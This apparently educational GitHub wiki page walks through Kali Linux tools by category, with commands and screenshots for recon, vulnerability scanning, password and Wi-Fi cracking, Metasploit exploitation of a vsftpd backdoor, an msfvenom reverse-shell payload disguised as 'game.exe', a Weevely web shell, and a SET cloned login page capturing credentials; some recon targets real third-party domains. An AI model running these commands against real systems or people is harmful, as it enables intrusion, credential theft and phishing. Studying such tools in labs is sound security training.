# Exploring the kali linux tools # 










## Information Gathering Tools ##



### Nmap ###

High Level summary 

>  NMAP, the Network Mapper. NMAP is designed for network exploration and security    auditing. It can scan a host or series of hosts using IP packets looking for hosts and devices and the ports, services, and applications running on those hosts and devices.

Recommendation

> For identifying and assessing potential vulnerabilities within a target system or network. Its ability to perform comprehensive port scanning, service version detection, and operating system fingerprinting enables penetration testers to gain valuable insights into the target environment.

 NMAP SCAN TYPES

-sS TCP SYN stealth port scan (default for root user)

-sP Ping Scan

-sU Udp port scan 

-sT TCP connect() port scan (default for normal user)


![Screenshot 2023-12-29 225317](https://github.com/anandurdas11/Exploring_Cyber_security/assets/83402050/a31e7b3f-c058-4783-bcb1-aec79929944d)


-sV this command can be used give services running on the machine and its detail 

	nmap -sV ip_address 

![nmap-sV](https://github.com/anandurdas11/Exploring_Cyber_security/assets/83402050/93e4f519-aae9-4e1f-b0f4-67860a92cbc4)

  so we can see in the above image many services along with the detials such as    version etc are listed in the scan.


	nmap -O ip_address can help to identify the os the target is system is running 

![Screenshot 2023-12-30 082754](https://github.com/anandurdas11/Exploring_Cyber_security/assets/83402050/48581df1-a9cd-4b66-a6b7-1e13eb459549)

So here we can see the os details


	nmap -sP network address 


This -sP flag help in discovering the live hosts in the network 

![Screenshot 2023-12-30 083309](https://github.com/anandurdas11/Exploring_Cyber_security/assets/83402050/84a4c23c-cbe5-4140-8e98-319d2a439937)

Service enumeration 

>  Nmap is capable of service enumeration, which involves identifying the services running on open ports.



### Netdiscover ###

High Level summary

> Netdiscover  used to inspect your network ARP traffic, or find network addresses using auto scan mode, which will scan for common local networks.

Recommendation

> It can be used when we have to discover the live devices in the network


	sudo netdiscover -r network_address


![image](https://github.com/anandurdas11/Exploring_Cyber_security/assets/83402050/243e5085-d404-4493-886d-040ff50f23b4)


Service enumeration

> N/A


### Dmitry ###

High Level summary

> Dmitry stands for **DeepMagic** Information Gathering Tool. This tool is mainly used for informatation gathering it help in getting many useful info like emails related to website , finding subdomain , where the server is located etc.

Recommendation

> This command-line tool can be used in passive reconnaissance by extracting details such as subdomains, WHOIS information, network infrastructure, and email addresses associated with a target domain.

	dmitry -s domain 

This command will help in finding the sub domains of the website main domain 

![image](https://github.com/anandurdas11/Exploring_Cyber_security/assets/83402050/f1f59c9a-1935-4799-be24-b8dde8577125)

we can see in the above example the we are trying to find subdomain of ***amrita.edu*** we can see  that tool have provided as with subdomains info 



	dmitry -e domain

 with the  help ***-e*** flag we can find the emails related to that domain 

  ![image](https://github.com/anandurdas11/Exploring_Cyber_security/assets/83402050/5889e85a-be22-419c-b3d7-c7fd7cfa7942)

we can see that we got email  ganesh@am.amrita.edu 

Service enumeration

> N/A



## Vulnerability Analysis ##


### Nikto ###

High Level summary

> 
> - Nikto is a powerful tool used by hackers and penetration testers to scan websites for vulnerabilities. 
> - It helps identify the weakest link in a target, making attacks more efficient. It  requires specific types of information like IP addresses, web domains, or SSL-enabled websites to perform scans.

Recommendation

> It can be recommended when we have to find well known vulnerabilities in website.


`nikto -h ip or domain_name` 

 The above command takes ip or domain name as input and scans for vurnerabilities

![image](https://github.com/anandurdas11/Exploring_Cyber_security/assets/83402050/f65876b9-f264-409e-83fc-01d3d5fc567f)

when we can ***amrita.edu*** its give some results such as

***target ip*** 
***target port***


`nikto -h ip or domain -ssl`

this command helps to  scan website that uses https 

![image](https://github.com/anandurdas11/Exploring_Cyber_security/assets/83402050/f65876b9-f264-409e-83fc-01d3d5fc567f)

so we can see the output it is giving the ssl information 

Service enumeration

> N/A


### Legion ###

High Level summary

> This tool gives information about various services and other information machines like cves etc. It also gives info various scripts that can be used on the target.

Recommendation

> It is recommended to use when we have to scan the ports of the target and get info about the services running on that port.

![image](https://github.com/anandurdas11/Exploring_Cyber_security/assets/83402050/5ed51564-df84-4bb0-9836-7d11224544b4)

The image shows the various `services` that are running on the target machine 

![image](https://github.com/anandurdas11/Exploring_Cyber_security/assets/83402050/754d697a-bd7c-47e3-b473-cf5151ca49a5)

The above image shows various `scripts` the machine is vulnerable too.

Service enumeration

> N/A


### Nmap Script ##

High Level summary

> The **N**map **S**cripting **E**ngine (NSE) is an incredibly powerful addition to Nmap, extending its functionality quite considerably. NSE Scripts are written in the _Lua_ programming language, and can be used to do a variety of things: from scanning for vulnerabilities, to automating exploits for them.

Recommendation

> This can be  recommended when we have run certain prebuilt scripts against a particular port or service.

![image](https://github.com/anandurdas11/Exploring_Cyber_security/assets/83402050/1d9f0c81-74fd-4fbf-98cb-c6d20fdab231)

So we can see that when run the scan on the targe machine `192.168.219.129` we got see  that it is vulnerable to script `ftp-anon` so we can try to exploit it.

![image](https://github.com/anandurdas11/Exploring_Cyber_security/assets/83402050/4a20d1e1-e928-44a0-abf1-d5cfa63450cb)

So we can see that we use anonymous as the username and password we get the fpt connection to target machine and we are `in!!!`.

Service enumeration

> Yes it can be used for service enumeration



## Web Application analysis ##


### Burp suite ###

High Level summary

> Burp Suite is a cybersecurity tool designed for web application security testing.
> It is help in finds bugs in the websites and is gui based tool.

Recommendation

> It can used when we have perform web based attacks , login brute force attacks finding bugs etc.


Burp Suite is a cybersecurity tool designed for web application security testing.
It is help in finds bugs in the websites and is gui based tool.

There are 3 additions of burp suite 

1. Burp suite community (Free)
2. Burp suite  professional 
3. Burp suite Enterprise 

It contain many features some  them are 

- **Proxy:** Burp Suite acts as a proxy server between the user's browser and the target web application. It allows the user to intercept and modify the communication between the two, enabling the analysis and manipulation of HTTP requests and responses.

- **Intruder:** Burp Intruder is a powerful tool for performing automated attacks against web applications. It can be used to test the susceptibility of an application to different types of attacks, such as brute force and parameter tampering.


![image](https://github.com/anandurdas11/Exploring_Cyber_security/assets/83402050/d5b6f760-9ada-4df4-8850-538959d78de9)

this proxy tab of burp suite we can turn on intercept and intercept the request.
Like shown below 

![image](https://github.com/anandurdas11/Exploring_Cyber_security/assets/83402050/f3849e8c-c9c4-4fdc-9c62-ff3a309e5433)

Here we are requesting a login we can see below how the request is send 

![image](https://github.com/anandurdas11/Exploring_Cyber_security/assets/83402050/35146982-76bc-4db1-bffd-5414ed5fa88d)

so we can manipulate the request and forward it or we can perform brutteforce and other attacks.

Service enumeration

> N/A


### What Web ###

High Level summary

> WhatWeb identifies websites. It recognises web technologies including content management systems (CMS), blogging platforms, statistic/analytics packages, JavaScript libraries, web servers, and embedded devices.

Recommendation

> WhatWeb is recommended for use in situations where there's a need for quick and automated identification of web technologies and frameworks utilized by a given website.


![image](https://github.com/anandurdas11/Exploring_Cyber_security/assets/83402050/88f396ec-d48c-4bbe-acc1-2800cf02f65c)

`whatweb -v -a 1 website or ip_of_website `

This command scans website with aggression level set to 1 -v is for more readablility 

Service enumeration

> N/A


### Dirbuster ###

High Level summary

> DirBuster is a multi threaded java application designed to brute force directories and files names on web/application servers. It helps in finding the hidden directories in the websites.

**Recommendation**

> It is recommended to use when we got website and find the hidden directories.

![image](https://github.com/anandurdas11/Exploring_Cyber_security/assets/83402050/5d6723fb-4971-47c7-9ab0-18fbd52431fc)

It take input the website url and the wordlist to use.

![image](https://github.com/anandurdas11/Exploring_Cyber_security/assets/83402050/ffecbe52-d4e4-4908-89f6-9dbc78dfffb0)

So we can see after giving the url and selecting the wordlist it scans for the hidden directories.

Service enumeration

> N/A


## Database  Management ##


### SqlMap ###

High Level summary

> Sqlmap is an **open-source penetration tool** that automates the process of detecting and exploiting SQL injection flaws and taking over database servers.

Recommendation

>Sqlmap is recommended for use when conducting security assessments or penetration tests that involve identifying and exploiting SQL injection vulnerabilities in web applications.

![image](https://github.com/anandurdas11/Exploring_Cyber_security/assets/83402050/65ee2b06-8841-4826-8d32-08ee8e34d523)


`sudo sqlmap -u "http://192.168.219.129/mutillidae/index.php?page=user-info.php" -dbs`

This command helps in scanning the specifying url and scanning for databases

Service enumeration

> N/A


## Password Attacks ##

### Hash Identifier ###

High Level summary 

> As the name is it used to identify the type of hashes that is given as input further based on the hash information we can crack hash using any other tools.

Recommendation

> It is recommended to use when we got a unknown hash and we have to identify it.


![image](https://github.com/anandurdas11/Exploring_Cyber_security/assets/83402050/194f32ed-f9b9-47f0-8380-05fe7ded9feb)

Is we can see in the above image the given input hash MD5 


### Hashcat ###

High Level summary

> Hashcat is a robust and versatile password-cracking tool designed for recovering lost or forgotten passwords by employing various attack methods, including brute-force, dictionary attacks, and advanced techniques like mask attacks.

Recommendation 

> It can be used when we have got a hash and we have crack it and can be used when we have to perform brutte force attack.


suppose we have a password that is encrypted by md5 hash like this 

`e10adc3949ba59abbe56e057f20f883e`

so we have to crack it 

`sudo  hashcat -m 0 -a 0 passwork.txt /usr/share/wordlists/sqlmap.txt -o cracked2.txt`

what the above command mean is that where using `hashcat` `-m 0` means md5 which can found in the hashcat man page `-a 0` it is specifying the attack type in our case straight then we are the giving the file that contains password hash i.e `passwork.txt` then specify the path of the wordlist to crack it then we define the output file by `-o`

![image](https://github.com/anandurdas11/Exploring_Cyber_security/assets/83402050/414f55d7-502a-4770-8585-b5adce09b323)

![image](https://github.com/anandurdas11/Exploring_Cyber_security/assets/83402050/414f55d7-502a-4770-8585-b5adce09b323)

Here we can see that it showing that the password is cracked now if we try to read the output file by ` sudo cat cracked2.txt` we get the following output shown below: 

![image](https://github.com/anandurdas11/Exploring_Cyber_security/assets/83402050/1977b2b1-001b-4e82-8980-b1fe6e5de8b2)

Service enumeration

> N/A


### Medussa ###

High Level summary 

> Medusa is a modular, speedy, and parallel, login brute-forcer. It is a very powerful and lightweight tool. Medusa tool is used to brute-force credentials in as many protocols as possible which eventually lead to remote code execution. It currently has over 21 modules, some of which are:  PcAnywhere, POP3, CVS, FTP etc.

Recommendation 

>  It can be used when we have brutte force passwords of the some service running on the ports . 


So lets try bruteforce into ssh of a user named `test`

![image](https://github.com/anandurdas11/Exploring_Cyber_security/assets/83402050/8858fabf-9f93-49fd-a271-0553c7b91552)

`medusa -h 192.168.219.141 -u test -P /usr/share/wordlists/rockyou.txt -M ssh -n 22`

This is command used here `-h` specify the host `-u` for username `-P` for password list `-M` for specifying the service `-n `  to specify the port and we can see here  that the password is 
`12345`

Service enumeration

> By brutte forcing the credential of the  certain service lead to service enumeration.

## Wireless attacks ##


### Wifite ###

High Level summary

> Wifite is a tool to audit WEP or WPA encrypted wireless networks. It uses aircrack-ng, pyrit, reaver, tshark tools to perform the audit.

Recommendation

> It can be used for brutte forcing the wifi password with predefined list of password.

![image](https://github.com/anandurdas11/Exploring_Cyber_security/assets/83402050/b87d46a2-4528-4158-9d56-c9c468201260)

So in the above image we are using `wifite` with wordlist `rockyou.txt` , We can see many wifi network around as and there encryption now suppose we are attacking  the wifi `Oneplus 7` then we select it then 


![image](https://github.com/anandurdas11/Exploring_Cyber_security/assets/83402050/e2eaeb59-c132-4e97-8f2f-12dc4d0e8ee2)

So it wait for `pmkid` capture then it performs `deauth` attack on the clients then captures the `handshake` and try to `crack` the password by `brutteforce`.

Service enumeration

> N/A


### Aircrack-ng ###

High Level summary 

> Aircrack is an **all in one packet sniffer**, **WEP** and **WPA/WPA2 cracker**, **analyzing tool** and **a hash capturing tool**. It is a tool used for wifi hacking. It helps in capturing the package and reading the hashes out of them and even cracking those hashes by various attacks like dictionary attacks.

Recommendation 

> It can be used for cracking the wifi passwords and can be used  to create fake access points .

![image](https://github.com/anandurdas11/Exploring_Cyber_security/assets/83402050/b3313f52-df0f-4f91-b3d4-3a219edd1b53)

We first connect the wireless adapter to the machine we can see wireless interface `wlan0`
Then we turn on the monitor mode on the `wlan0` using the command 

	 airmon-ng start wlan0 

![image](https://github.com/anandurdas11/Exploring_Cyber_security/assets/83402050/2a100835-80a0-4aee-8630-f784e8cd43ea)

we use the `airodump-ng` command to check for the available wifi networks we get the following output.

![image](https://github.com/anandurdas11/Exploring_Cyber_security/assets/83402050/03a8c1d2-5a73-439b-922f-74d4e6e5b740)

we see here various wifi with` bssid` `channel number `etc.
we have select any  bsssid we can use the following command to monitor it.
`airodump-ng -c 10 --bssid of the network -w interface name `

![image](https://github.com/anandurdas11/Exploring_Cyber_security/assets/83402050/6bb01219-538c-4b44-adee-ba978614d065)

It showing the information about the `station` that is connected to  we can send the `deauthentication` codes and capture the` handshake` .
For sending  the `deauthentication` following the command :
`aireplay-ng -0 2 -a _STATION BSSID_ -c _NETWORK BSSID_ wireless interface`

![image](https://github.com/anandurdas11/Exploring_Cyber_security/assets/83402050/770a93f7-c68e-45d6-80e8-b4bd2d1caaed)

It wait and capture the packet and using the .pcap file we can crack the password

Service enumeration

> N/A 

### Reaver ###

High Level summary 

> Reaver performs a brute force attack against an access point’s Wi-Fi Protected.

Recommendation

> It can be used to find the acces point and launch a brute force attack .

![image](https://github.com/anandurdas11/Exploring_Cyber_security/assets/83402050/9c415d5a-b751-40c1-8507-bac4e76f01d8)

First we can scan the available networks with `airodump-ng` and selected one network and we will take the `bssid` of that network and we will give the input to the `reaver` and try to `brutteforce` 
the `password`.

`sudo reaver -i wlan0mon -b 7C:45:D0:0B:60:E8 -v`

In this  command we will specfying the interface `-i` `-b` for bssid `-v` for verbosity.

![image](https://github.com/anandurdas11/Exploring_Cyber_security/assets/83402050/fbec76a6-7dfb-42c7-b099-98522a8ef3a0)

So we can see here that we are trying to brutteforce the password.

Service enumeration

> N/A

## Reverse Engineering ##


### Nasm ###

High Level summary

> NASM stands for Netwide Assembler. It's a popular assembler for the x86 architecture used in many Unix-like operating systems, including Linux.
> 
> NASM take assembly language code, which is a low-level programming language that closely maps to machine code, and convert it into machine code or object code that a computer's processor can understand and execute.
> 
> Lets try take simple assembly language code that prints hello world to execute able code and then try to analyze it.

Recommendation 

> It can be used when we have run and analyze the assembly level code.



	section .data
	    hello_message db 'Hello, World!', 0
	
	section .text
	    global _start

	_start:
    ; write hello message to stdout
    mov eax, 4         ; syscall number for sys_write
    mov ebx, 1         ; file descriptor 1 (stdout)
    mov ecx, hello_message ; pointer to the message
    mov edx, 13        ; length of the message
    int 0x80           ; make syscall

    ; exit the program`
    mov eax, 1         ; syscall number for sys_exit
    xor ebx, ebx       ; exit code 0
    int 0x80           ; make syscall

we try execute the above code using `NASM`.

![image](https://github.com/anandurdas11/Exploring_Cyber_security/assets/83402050/325e2df8-635c-4886-8828-990b488dea25)

`nasm -f elf32 hello.asm -o hello.o`

this command converts assembly code to object file.

`ld -m elf_i386 hello.o -o hello`

This command is used to convert the object file to execute table .

This tool Nasm very useful when we have understand the machine level language and what it does.


### Radare2 ###

High Level summary 

> Radare2 is an open-source framework for reverse engineering and binary analysis. It provides a comprehensive set of tools for examining, analyzing, and understanding binary files.

Recommendation 

> It mainly recommended to use when we work with hexadecimal code .

Utilities available in Radare2 are mentioned below:

![image](https://github.com/anandurdas11/Exploring_Cyber_security/assets/83402050/602dfa91-1e0b-4c39-af28-6d2affe9f872)

`rasm2 -d 9090`

this command will diassemble the hexadecimal value 

![image](https://github.com/anandurdas11/Exploring_Cyber_security/assets/83402050/6a885798-8a9f-4041-afd4-7b72bcb6d9c3)

`9090` stands for no operation.

we can take another lets try `6060`

![image](https://github.com/anandurdas11/Exploring_Cyber_security/assets/83402050/b0952ead-c4b6-45b1-b902-07dbe4501107)

so hexa stands for `pushal`

It helps convert back to hex 

![image](https://github.com/anandurdas11/Exploring_Cyber_security/assets/83402050/ad0c7a8f-f37d-4030-a3da-793bb24b2705)

We can also analyze the binary file with radare2 lets take simple c program 

		#include<stdio.h>
		 void main(){
		 int a = 9,b=8;
		  int result = a+b;
		  printf(result);
		 }

Now  we generate executable and analyze it 

![image](https://github.com/anandurdas11/Exploring_Cyber_security/assets/83402050/12760f36-7122-4597-a254-86a75b7560c8)

So we can see that we getting the assembly code and we can analyze it.


Service enumeration 

> N/A


## Exploitation tools ##


### Searchsploit ###

High Level Summary 

> **SearchSploit** is a command-line search tool for Exploit-DB that allows you to take a copy of the Exploit Database with you. SearchSploit is very useful for security assessments when you don’t have Internet access because it gives you the power to perform detailed offline searches for exploits in the saved Exploit-DB.

Recommendation 

> It is recommended to use we got the details of some devices like service info we have to find the whether or not there exit any exploit or not .

![image](https://github.com/anandurdas11/Exploring_Cyber_security/assets/83402050/15744658-a41e-4432-8ff2-218e37d4c2bb)

suppose we are taking the vulnerable machine here i.e `192.168.219.129` we get some info about the services that are running on the port here take port `21` so the service running on the port `21`
is `vsftpd 2.3.4` if try check for the possible exploit in `searchsploit` we get the following result:

![image](https://github.com/anandurdas11/Exploring_Cyber_security/assets/83402050/170d229d-56f8-45ba-99e1-924e66de7671)

So we can see that `vsftpd 2.3.4` is vulnerable to `Backdoor command execution` it also gives info where can find it here we can `2 option shows metasploit`.

Service enumeration

> N/A

### Metasploit ###

High Level summary 

> Metasploit is **an open-source platform that supports vulnerability research, exploit development, and the creation of custom security tools**.It contains many exploits and we can get exploit to many well known vulnerabilities. And it also supports some scanners to.

Recommendation

> It can be used when we have to exploit any CVE that is in the target system or any other   
> vulnerability that exploited using Metasploit.

In the previous tool we found that the `vsftpd 2.3.4` can be exploited using a exploit in `metasploit` let's try to exploit it.

![Screenshot 2024-01-01 213242](https://github.com/anandurdas11/Exploring_Cyber_security/assets/83402050/4ceaee44-0753-489c-b865-e54a578e7864)


In this image we see that the exploit for `vsftpd 2.3.4` we have to select it by saying `use 1` after that we will give the target ip `192.168.219.129` after setting ip we will just type the command `exploit` and we get the following result.

![image](https://github.com/anandurdas11/Exploring_Cyber_security/assets/83402050/91c57c5d-a79b-4453-bd54-79c940b2c274)


we can see that we got shell on the target machine .


Service enumeration

> It helps check whether service can be exploited or not 


### Msfvenom ###

High Level summary 

> By using the msfvenom we can generate payload means a backdoor or virus to gain the access to the target computer.

Recommendation 

> It is recommended to use when we have to create custom payload for gaining access to the target system.

![image](https://github.com/anandurdas11/Exploring_Cyber_security/assets/83402050/6c9e9787-4635-4cc0-a8f5-91ae295a230f)

`sudo msfvenom -p windows/meterpreter/reverse_tcp LHOST=192.168.219.141 -f exe -o /var/www/game.exe 
`
So in this command we try generate `reverse_tcp` payload with `LHOST` it will be  a `.exe ` file 
that is stored at `/var/www/` and name is `game.exe` 

![image](https://github.com/anandurdas11/Exploring_Cyber_security/assets/83402050/cda082af-7844-402a-b321-5ff9a8f07bf9)

so we have the game file in the target windows computer in kali machine we will listen for the connection using metsaploit.

![image](https://github.com/anandurdas11/Exploring_Cyber_security/assets/83402050/16e3e1c7-ccf9-4777-a793-61ed118d8a1b)

Here we are listening for the incoming connection using the` expliot/multi/handler`  when launch the payload in the target system we will get `meterpreter shell`

![image](https://github.com/anandurdas11/Exploring_Cyber_security/assets/83402050/ef7fdea8-67c3-48c9-85c1-fc22876492ab)

So we can see that we got `reverse shell` access to the target system and we can see the system info by typing `sysinfo` command.

Service enumeration

> N/A

## Sniffing and Spoofing tools ##

### Wireshark ###

High Level summary 

> Wireshark is **a free and open-source packet analyzer tool used for network troubleshooting, analysis, and communication protocol development and education**. It captures network traffic from ethernet, Bluetooth, wireless (IEEE.802.11), and frame relay connections, among others, and stores that data for offline analysis.

Recommendation 

> Wireshark is recommended for use when in-depth network packet analysis is required. This powerful open-source tool allows users to capture, analyze, and dissect network traffic, providing insights into the communication between devices on a network.



![image](https://github.com/anandurdas11/Exploring_Cyber_security/assets/83402050/a3f3e076-d440-46da-9f7f-94c81771908d)

This image shows the main page of the wireshark it contains many options for capturing the traffic the we select interface eg `eth0` for etherenet we can see that some traffic going through `eth0`
we can select the `interface` and start the capture.

![image](https://github.com/anandurdas11/Exploring_Cyber_security/assets/83402050/67412ef9-6403-4425-af9e-7830a5809bc4)

This image shows the traffic that is captured by browsing the internet we can check various protocals eg lets check `http`

![image](https://github.com/anandurdas11/Exploring_Cyber_security/assets/83402050/65145515-dd71-4175-be55-741650ffa19b)

we type `http` search tab we get the all the http request in the capture.

Service enumeration 

> N/A

### TcpDump ###

High Level summary 

> This program allows you to dump the traffic on a network. tcpdump is able to examine IPv4, ICMPv4, IPv6, ICMPv6, UDP, TCP, SNMP, AFS BGP, RIP, PIM, DVMRP, IGMP, SMB, OSPF, NFS and many other packet types.

Recommendation 

> It can be used to print out the headers of packets on a network interface, filter packets that match a certain expression. You can use this tool to track down network problems, to detect attacks or to monitor network activities.


`sudo tcpdump -i eth0 -v ` 

we use `tcpdump` command to run tcpdump `-i` to specify interface here we are using `eth0` interface that is ethernet `-v`  increase the verbosity are make the output more readable.

![image](https://github.com/anandurdas11/Exploring_Cyber_security/assets/83402050/2b7236f3-3447-4e2e-a6de-19788a0f45f4)

when we are opening the website we get info which protocol being used and the header content of that protocol that is being used.


Service enumeration

> N/A

### Macchanger ###

High Level summary 


> GNU MAC Changer is an utility that makes the maniputation of MAC addresses of network interfaces easier. MAC addresses are unique identifiers on networks, they only need to be unique, they can be changed on most network hardware.

Recommendation

> It is recommended to use when we need a specific kind of mac to enter the target network.

So we will try to change  original `MAC` of the machine .

![image](https://github.com/anandurdas11/Exploring_Cyber_security/assets/83402050/eea3920b-1218-465e-9190-e8c7627c13e7)

So we can see that the original mac is ` 00:0c:29:6f:8e:75 `

![image](https://github.com/anandurdas11/Exploring_Cyber_security/assets/83402050/b9f2a86c-8df1-4434-b4cb-21ad6210eaa5)

Our previous `00:0c:29:6f:8e:75` we are changing to `00:a6:29:66:86:76`.

![image](https://github.com/anandurdas11/Exploring_Cyber_security/assets/83402050/ec59414c-a65b-4e1f-8956-7b6f1e4ee290)

we can see that the mac address is changed.

Service enumeration

> N/A


## Post exploitation ##


### Powersploit ###

> PowerSploit is a collection of PowerShell scripts that aid penetration testers and red teamers in various post-exploitation activities on Windows systems.
> It generally contains many powershell scripts that help in perform further exploitation in windows.

Recommendation 

> It can used in situation we have to create a powershell based exploit or when we are designing a bad usb that will be used in windows.


![image](https://github.com/anandurdas11/Exploring_Cyber_security/assets/83402050/131c0006-bede-41ff-9926-d2ac893c7c4c)

We can see here there are many scripts like `Antivirusbypass` , `Codeexecution` etc.
Suppose we send any powershell payload to windows machine we start listening for the incoming connection using `multi/handler` then we can get reverse shell .

Service enumeration

>some modules within Powersploit may be leveraged for information gathering during the post-exploitation phase, potentially leading to service enumeration on compromised systems.


### Netcat ###

High Level summary 

> A simple Unix utility which reads and writes data across network connections using TCP or UDP protocol. It is designed to be a reliable “back-end” tool that can be used directly or easily driven by other programs and scripts. At the same time it is a feature-rich network debugging and exploration tool, since it can create almost any kind of connection you would need and has several interesting built-in capabilities.

Recommendation

> It is recommended for use in various scenarios such as network testing, debugging, and file transfer. Its ability to establish connections, listen on ports, and transfer data makes it valuable for network exploration and troubleshooting.


![image](https://github.com/anandurdas11/Exploring_Cyber_security/assets/83402050/79051cb9-c225-4e82-b886-f0e12711d516)

suppose when generated and ran the payload in the target machine we got the reverse shell using netcat

Service enumeration 

> N/A


### Weevely ###

High Level summary 

> Weevely is a stealth PHP web shell that simulate telnet-like connection. It is an essential tool for web application post exploitation, and can be used as stealth backdoor or as a web shell to manage legit web accounts, even free hosted ones.

Recommendation 

>Weevely is recommended for use in situations where a compact and stealthy webshell is needed for remote administration, post-exploitation, and lateral movement in web environments.


![image](https://github.com/anandurdas11/Exploring_Cyber_security/assets/83402050/29f06f49-a102-40b7-afdb-a3e76988d446)

We create a backdoor using the command `sudo weevely generate pass shell.php`


![image](https://github.com/anandurdas11/Exploring_Cyber_security/assets/83402050/511c724b-835b-4cc3-bd99-ffe17bbe68b5)

We upload the generated shell 

![image](https://github.com/anandurdas11/Exploring_Cyber_security/assets/83402050/3612a704-3163-4992-9184-675362294b92)

We connect to the uploaded shell and we get shell on the target site.

Service enumeration

> N/A


## Forensic Tools ##


### Binwalk ###

High-Level Summary

> Binwalk is a great tool when we have a binary image and have to extract embedded files and executable codes out of them.

Recommendations

> It is even used to identify the files and codes which are embedded inside the firmware images. Binwalk is compatible with magic signatures for UNIX file utility as it uses libmagic library.


Service Enumeration

> N.A.



### Autopsy

High-Level Summary

> Autopsy is a digital forensics tool that is used to gather the information form forensics. Or in other words, this tool is used to investigate files or logs to learn about what exactly was done with the system.

Recommendations

> It could even be used as a recovery software to recover files from a memory card or a pen drive.


Service Enumeration

> N.A.




## Reporting Tools ##


### Cherry tree ###

High Level summary 

> CherryTree is a hierarchical note taking application, featuring rich text, syntax highlighting, images handling, hyperlinks, import/export with support for multiple formats, support for multiple languages, and more.\

Recommendation 

> It is recommended use for affective note and report making 

![Screenshot 2024-01-03 223924](https://github.com/anandurdas11/Exploring_Cyber_security/assets/83402050/b2db26a5-34d4-40af-ae89-901049dcb1e5)

Service enumeration 

> N/A 

### Pipal ###

High Level summary 

> Pipal is a password analysis and research tool used to analyze password lists and patterns, providing insights into password security and helping identify common or weak passwords.

Recommendation 

> It is recommended to use when we have analyze certain wordlist that is manually created and test it's efficiency.

![Screenshot 2024-01-03 225354](https://github.com/anandurdas11/Exploring_Cyber_security/assets/83402050/8a0a8f94-e3c6-455a-a0b1-c9737ecfc51d)

so we  can see that it analyzed the sqlmap.txt and give the features in inside it.

Service enumeration 

> N/A 


### Cutycapt ###

High Level summary 

> CutyCapt is a small cross-platform command-line utility to capture WebKit’s rendering of a web page into a variety of vector and bitmap formats, including SVG, PDF, PS, PNG, JPEG, TIFF, GIF, and BMP.

Recommendation 

> Cutycapt is recommended for use when there is a need to capture screenshots of web pages from the command line.

![image](https://github.com/anandurdas11/Exploring_Cyber_security/assets/83402050/a42f9f97-2a12-4d40-bd7a-beff215bd596)

Here we are trying to get the instgram image 

![image](https://github.com/anandurdas11/Exploring_Cyber_security/assets/83402050/1900adf3-8986-44b9-aa34-02512c103b1e)

When say `display insta.jpg` we get the above output.

Service enumeration 

> N/A 



## Social Engineering Tools ##

### SET(Social Engineering Tool kit) ###


High Level summary 

> The Social-Engineer Toolkit (SET) is an open-source Python-driven tool aimed at penetration testing around Social-Engineering.It can be used to perform various social engineering attacks like email phisphing, site phisphing etc.

Recommendatiom 

>  It is recommended use we have perform social engineering based attack for getting more info such username , password  this tool can  be used for fake emails, fake clone  of the website . 

![image](https://github.com/anandurdas11/Exploring_Cyber_security/assets/83402050/acc723d5-d0d3-47c4-90fa-f80a4edb1674)

The above image shows the list of attack that we can perform.

So here we will be take a look at `Website Attack Vectors` this mainly used for web based attacks.

![image](https://github.com/anandurdas11/Exploring_Cyber_security/assets/83402050/55167477-7982-4c5a-8e09-e019e52bca96)

So we can see here there many methods so here we are intersted in getting the Credential of the users so we will select 3.

![image](https://github.com/anandurdas11/Exploring_Cyber_security/assets/83402050/d5bb99aa-99b4-40ed-9e1e-ada54a958139)

So in this also we have many options i.e we can clone a website or we can use template we will trying to clone `tryhackme.com/login` 

![image](https://github.com/anandurdas11/Exploring_Cyber_security/assets/83402050/26d57f66-fb0c-41f2-95cd-1580f190c195)

So we have cloned the webpage and we are giving the server ip where it will give the details and after cloning the site is up running in the server port 80.

![image](https://github.com/anandurdas11/Exploring_Cyber_security/assets/83402050/22e60a5f-ace3-4579-87df-15b4785402ca)

So this the cloned website we can see that it looks exactly like the original tryhackme login page so we put here some details and check whether we can get it or not .

![image](https://github.com/anandurdas11/Exploring_Cyber_security/assets/83402050/423efb5c-3600-4bb8-be4f-146956a08c58)

So we see here that successfully got email and password detials.


Service enumeration 

> N/A 


### Maltego ###

High Level summary 

> Maltego is a tool that leverages open-source intelligence (OSINT).Maltego is a vital tool in the arsenal of a penetration tester. As a graphical link analysis tool, it lets you visualize connections within complex data sets, displaying interconnected links. By analyzing information from various sources such as public websites, email addresses, social media, and cryptocurrency transactions, Maltego aids in uncovering hidden relationships and patterns.

Recommendation 

>  Maltego is recommended for use in situations where comprehensive data reconnaissance and visualization are crucial for investigations, threat intelligence, and cybersecurity analysis. And also used when we have limited info about of the target.


![image](https://github.com/anandurdas11/Exploring_Cyber_security/assets/83402050/7bb03d56-b560-42c5-8716-3d55f42c8a01)

So this the GUI of maltego .

![image](https://github.com/anandurdas11/Exploring_Cyber_security/assets/83402050/52056148-5a1a-4d40-86c2-c3d3252e77be)

As we seen earlier about maltego gives graphical representation so we create new graph we can select ant entity type based on the information that we have.
So here suppose we have website link www.instagram.com 

![image](https://github.com/anandurdas11/Exploring_Cyber_security/assets/83402050/1491257a-6d48-4c0a-a49d-6d89037ccedb)

So created the website entity, and now we will start scanning.

![image](https://github.com/anandurdas11/Exploring_Cyber_security/assets/83402050/4470ec50-9be0-4aa6-82c5-e608a2f43cc5)

when say run all transformer we select many options like `what format file we should select` what keywords we should look for etc.

![image](https://github.com/anandurdas11/Exploring_Cyber_security/assets/83402050/3b5dfbae-f2d8-4796-ae6a-06aa3f9be49c)

So we can see here we got some info like `email,ip,google-analytics` this tools more useful when there many sensitive data exposure on website.

Service enumeration 

> N/A


### MsfVenom ###

Please refer [exploitation tools](https://github.com/anandurdas11/Exploring_Cyber_security/wiki/Exploring-the-kali-Tools#msfvenom).